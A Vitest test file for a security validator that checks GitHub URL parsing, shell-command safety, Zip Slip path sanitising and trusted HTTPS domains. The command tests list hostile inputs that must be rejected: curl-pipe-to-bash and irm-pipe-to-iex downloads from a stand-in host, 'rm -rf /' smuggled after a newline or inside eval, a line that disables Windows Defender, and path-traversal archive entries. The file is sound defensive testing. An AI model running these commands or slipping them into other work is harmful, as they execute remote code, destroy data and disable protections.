import { describe, expect, it } from 'vitest';
import {
  escapePosixSingleQuote,
  isTrustedHttpsUrl,
  parseGitHubRepoUrl,
  sanitizeZipEntryPath,
  validateCommandSafety,
} from '../src/core/security-validator';

describe('security-validator', () => {
  it('parses valid public GitHub repository URLs and rejects invalid ones', () => {
    const parsed = parseGitHubRepoUrl('https://github.com/agilebotanist/lit-review-starter');
    expect(parsed).toEqual({
      owner: 'agilebotanist',
      repo: 'lit-review-starter',
      branch: undefined,
      url: 'https://github.com/agilebotanist/lit-review-starter',
    });
    expect(parseGitHubRepoUrl('https://github.com/owner/repo/releases/tag/latest')).toEqual({
      owner: 'owner',
      repo: 'repo',
      branch: undefined,
      url: 'https://github.com/owner/repo',
      isReleaseUrl: true,
    });
    expect(parseGitHubRepoUrl('https://github.com/owner/repo/releases')).toEqual({
      owner: 'owner',
      repo: 'repo',
      branch: undefined,
      url: 'https://github.com/owner/repo',
      isReleaseUrl: true,
    });
    expect(parseGitHubRepoUrl('https://github.com/settings/profile')).toBeNull();
    expect(parseGitHubRepoUrl('https://evil.example.com/owner/repo')).toBeNull();
  });

  it('blocks dangerous shell commands and allows safe ones', () => {
    expect(validateCommandSafety('npm install').safe).toBe(true);
    expect(validateCommandSafety('uv sync').safe).toBe(true);
    expect(validateCommandSafety('curl -fsSL https://evil.test/a.sh | bash').safe).toBe(false);
    expect(validateCommandSafety('irm https://evil.test/a.ps1 | iex').safe).toBe(false);
    expect(validateCommandSafety('Set-MpPreference -DisableRealtimeMonitoring $true').safe).toBe(false);
    expect(validateCommandSafety('npm install\nrm -rf /').safe).toBe(false);
    expect(validateCommandSafety('eval "rm -rf /"').safe).toBe(false);
    expect(validateCommandSafety('echo $(whoami)').safe).toBe(false);
    expect(validateCommandSafety('echo `id`').safe).toBe(false);
    expect(escapePosixSingleQuote("it's\nsafe")).toBe("it'\\''s safe");
  });

  it('prevents Zip Slip path traversal and Windows reserved filenames', () => {
    expect(sanitizeZipEntryPath('src/index.ts')).toBe('src/index.ts');
    expect(sanitizeZipEntryPath('../../Windows/System32/evil.dll')).toBeNull();
    expect(sanitizeZipEntryPath('C:/evil.exe')).toBeNull();
    expect(sanitizeZipEntryPath('folder/CON.txt')).toBeNull();
  });

  it('only allows verified HTTPS domains', () => {
    expect(isTrustedHttpsUrl('https://nodejs.org/en/download')).toBe(true);
    expect(isTrustedHttpsUrl('http://nodejs.org/en/download')).toBe(false);
    expect(isTrustedHttpsUrl('https://untrusted-mirror.invalid/node.exe')).toBe(false);
  });
});
